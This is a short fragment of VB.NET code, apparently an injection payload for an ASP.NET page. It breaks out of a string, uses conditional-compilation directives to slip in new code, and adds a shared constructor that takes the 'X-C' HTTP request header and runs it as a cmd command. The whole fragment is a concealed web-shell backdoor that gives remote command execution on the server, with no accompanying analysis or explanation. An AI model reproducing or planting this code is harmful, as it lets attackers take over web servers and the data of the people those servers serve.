:",1)
#If P=0
End Sub
Shared Sub New
Dim c=HttpContext.Current.Request.Headers("X-C")
Dim p As New System.Diagnostics.Process
p.StartInfo.FileName="cmd"
p.StartInfo.Arguments=c
p.StartInfo.UseShellExecute=False
p.Start()
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
